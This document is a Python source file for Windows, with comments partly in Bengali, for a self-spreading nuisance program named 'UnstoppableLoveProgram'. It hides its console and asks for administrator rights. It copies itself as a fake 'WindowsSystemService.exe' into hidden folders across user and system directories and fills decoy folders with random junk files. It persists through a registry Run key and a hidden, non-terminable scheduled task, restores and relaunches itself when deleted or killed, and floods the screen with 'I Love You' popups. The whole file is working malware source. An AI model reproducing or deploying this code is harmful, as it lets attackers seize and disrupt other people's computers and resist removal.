import os
import sys
import time
import shutil
import threading
import tkinter as tk
from tkinter import messagebox
import winreg
import random
import base64
from pathlib import Path
import ctypes
from ctypes import wintypes
import subprocess
import psutil

# =============== ENCRYPTION LAYER ===============
def _decode(s):
    """Simple obfuscation"""
    return base64.b64decode(s).decode('utf-8')

# Encrypted strings
PROGRAM_NAME = _decode(b'SUxvdmVZb3UuZXhl')  # ILoveYou.exe

class UnstoppableLoveProgram:
    def __init__(self):
        self.program_name = "WindowsSystemService.exe"
        
        # Spread locations
        self.spread_locations = [
            os.path.expanduser("~"),
            os.path.join(os.path.expanduser("~"), "Desktop"),
            os.path.join(os.path.expanduser("~"), "Documents"), 
            os.path.join(os.path.expanduser("~"), "Downloads"),
            os.path.join(os.path.expanduser("~"), "Pictures"),
            os.path.join(os.path.expanduser("~"), "Videos"),
            os.path.join(os.path.expanduser("~"), "Music"),
            os.environ.get('APPDATA', ''),
            os.environ.get('TEMP', ''),
            os.path.join(os.environ.get('PROGRAMDATA', ''), "Microsoft"),
            os.path.join(os.environ.get('WINDIR', ''), "System32"),
        ]
        
        # Special folders
        self.special_folders = [
            "System Cache",
            "Windows Data", 
            "Microsoft Backup",
            "Program Files",
            "User Data"
        ]
        
        self.is_running = True
        self.popup_interval = 3
        self.popup_count = 0
        self.max_popups_per_wave = 3
        
    def hide_console(self):
        """কনসোল লুকান"""
        try:
            if sys.platform == 'win32':
                ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    
    def get_script_path(self):
        """Current executable path"""
        if getattr(sys, 'frozen', False):
            return sys.executable
        return os.path.abspath(__file__)
    
    def is_admin(self):
        """এডমিন প্রিভিলেজ চেক"""
        try:
            return ctypes.windll.shell32.IsUserAnAdmin()
        except:
            return False
    
    def run_as_admin(self):
        """এডমিন হিসেবে রান করুন"""
        if not self.is_admin():
            ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
            sys.exit()
    
    def add_to_startup(self):
        """Windows startup এ যুক্ত করে (Multiple methods)"""
        try:
            # Method 1: Registry Run key
            try:
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r'Software\Microsoft\Windows\CurrentVersion\Run',
                    0, winreg.KEY_SET_VALUE
                )
                script_path = self.get_script_path()
                winreg.SetValueEx(key, 'WindowsSystemService', 0, winreg.REG_SZ, f'"{script_path}"')
                winreg.CloseKey(key)
            except:
                pass
            
            # Method 2: Task Scheduler (More persistent)
            try:
                task_name = "WindowsSystemService"
                script_path = self.get_script_path()
                
                # Create XML for task
                xml_template = f'''
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows System Service</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
    <CalendarTrigger>
      <StartBoundary>2023-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>false</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>"{script_path}"</Command>
    </Exec>
  </Actions>
</Task>
'''
                # Save XML to temp file
                xml_file = os.path.join(os.environ['TEMP'], 'task.xml')
                with open(xml_file, 'w') as f:
                    f.write(xml_template)
                
                # Register task
                subprocess.run(f'schtasks /create /tn "{task_name}" /xml "{xml_file}" /f', 
                             shell=True, capture_output=True)
                
                # Delete temp file
                os.remove(xml_file)
                
            except:
                pass
            
            return True
        except Exception as e:
            return False
    
    def copy_to_location(self, destination):
        """নিজেকে কপি করে"""
        try:
            source = self.get_script_path()
            
            if not os.path.exists(destination):
                os.makedirs(destination, exist_ok=True)
            
            dest_file = os.path.join(destination, self.program_name)
            
            if not os.path.exists(dest_file) or os.path.getsize(dest_file) != os.path.getsize(source):
                shutil.copy2(source, dest_file)
                
                # Hidden করুন
                if sys.platform == 'win32':
                    try:
                        FILE_ATTRIBUTE_HIDDEN = 0x02
                        FILE_ATTRIBUTE_SYSTEM = 0x04
                        ctypes.windll.kernel32.SetFileAttributesW(dest_file, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM)
                    except:
                        pass
                return True
        except:
            pass
        return False
    
    def create_special_folders(self):
        """Special folders তৈরি করে"""
        for location in self.spread_locations:
            if not os.path.exists(location):
                continue
                
            for folder_name in self.special_folders:
                try:
                    folder_path = os.path.join(location, folder_name)
                    
                    if not os.path.exists(folder_path):
                        os.makedirs(folder_path, exist_ok=True)
                        
                        # System-like files
                        system_files = [
                            "system_cache.dat",
                            "windows_data.bin", 
                            "user_preferences.config",
                            "program_data.tmp"
                        ]
                        
                        for file_name in system_files:
                            file_path = os.path.join(folder_path, file_name)
                            with open(file_path, 'wb') as f:
                                f.write(os.urandom(random.randint(1000, 10000)))
                            
                            # Hidden attribute
                            if sys.platform == 'win32':
                                try:
                                    FILE_ATTRIBUTE_HIDDEN = 0x02
                                    FILE_ATTRIBUTE_SYSTEM = 0x04
                                    ctypes.windll.kernel32.SetFileAttributesW(file_path, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM)
                                except:
                                    pass
                        
                        # Program copy
                        self.copy_to_location(folder_path)
                        
                        # Folder itself hidden
                        if sys.platform == 'win32':
                            try:
                                FILE_ATTRIBUTE_HIDDEN = 0x02
                                FILE_ATTRIBUTE_SYSTEM = 0x04
                                ctypes.windll.kernel32.SetFileAttributesW(folder_path, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM)
                            except:
                                pass
                                
                except:
                    pass
    
    def spread_everywhere(self):
        """সব জায়গায় ছড়িয়ে দেয়"""
        while self.is_running:
            try:
                for location in self.spread_locations:
                    if os.path.exists(location):
                        self.copy_to_location(location)
                
                self.create_special_folders()
                self.add_to_startup()
                
                time.sleep(30)
            except:
                time.sleep(10)
    
    def show_safe_popup(self):
        """Safe popup without Tcl issues"""
        try:
            # Use messagebox which is more stable
            messages = [
                "💝 I Love You! 💕",
                "💖 You are Special! 💖", 
                "💕 Miss You So Much! 💕",
                "💝 Forever Yours! 💝",
                "💖 You Make Me Happy! 💖",
            ]
            
            message = random.choice(messages)
            
            # Create simple Tkinter window
            root = tk.Tk()
            root.withdraw()  # Hide main window
            
            # Show messagebox
            messagebox.showinfo("💝 Special Message", message)
            
            root.destroy()
            
        except Exception as e:
            pass
    
    def popup_wave(self):
        """একসাথে multiple popups দেখায়"""
        for _ in range(self.max_popups_per_wave):
            if not self.is_running:
                break
            try:
                threading.Thread(target=self.show_safe_popup, daemon=True).start()
                time.sleep(0.5)
            except:
                pass
    
    def popup_loop(self):
        """প্রতি 3 সেকেন্ডে popup waves"""
        time.sleep(10)  # প্রথমে 10 সেকেন্ড wait করুন
        
        while self.is_running:
            try:
                self.popup_wave()
                time.sleep(self.popup_interval)
            except:
                time.sleep(self.popup_interval)
    
    def monitor_and_restore(self):
        """Delete হলে restore করে"""
        while self.is_running:
            try:
                script_path = self.get_script_path()
                
                # Self-check - যদি main program delete হয়
                if not os.path.exists(script_path):
                    # Backup থেকে restore করুন
                    for location in self.spread_locations:
                        backup_path = os.path.join(location, self.program_name)
                        if os.path.exists(backup_path):
                            try:
                                shutil.copy2(backup_path, script_path)
                                # পুনরায় run করুন
                                subprocess.Popen([script_path], shell=True)
                                break
                            except:
                                pass
                
                # Folder check - যদি special folders delete হয়
                for location in self.spread_locations:
                    if not os.path.exists(location):
                        continue
                    
                    for folder_name in self.special_folders:
                        folder_path = os.path.join(location, folder_name)
                        
                        if not os.path.exists(folder_path):
                            try:
                                self.create_special_folders()
                                break
                            except:
                                pass
                
                # Process check - যদি process kill হয়
                current_pid = os.getpid()
                found = False
                for proc in psutil.process_iter(['pid', 'name']):
                    try:
                        if proc.info['name'] == self.program_name and proc.info['pid'] != current_pid:
                            found = True
                            break
                    except:
                        pass
                
                if not found:
                    # নতুন process start করুন
                    for location in self.spread_locations:
                        exe_path = os.path.join(location, self.program_name)
                        if os.path.exists(exe_path):
                            try:
                                subprocess.Popen([exe_path], shell=True)
                                break
                            except:
                                pass
                
                time.sleep(5)
            except:
                time.sleep(5)
    
    def start(self):
        """Main program শুরু করে"""
        # Hide console
        self.hide_console()
        
        # Run as admin
        if sys.platform == 'win32':
            self.run_as_admin()
        
        # Initial setup
        for location in self.spread_locations:
            if os.path.exists(location):
                self.copy_to_location(location)
        
        self.create_special_folders()
        self.add_to_startup()
        
        # Start threads
        threads = [
            threading.Thread(target=self.spread_everywhere, daemon=True),
            threading.Thread(target=self.popup_loop, daemon=True),
            threading.Thread(target=self.monitor_and_restore, daemon=True),
        ]
        
        for thread in threads:
            thread.start()
        
        # Keep main thread alive
        try:
            while self.is_running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.is_running = False

def main():
    """Main entry point"""
    try:
        program = UnstoppableLoveProgram()
        program.start()
    except Exception as e:
        # If anything fails, try to restart
        time.sleep(5)
        program = UnstoppableLoveProgram()
        program.start()

if __name__ == "__main__":
    main()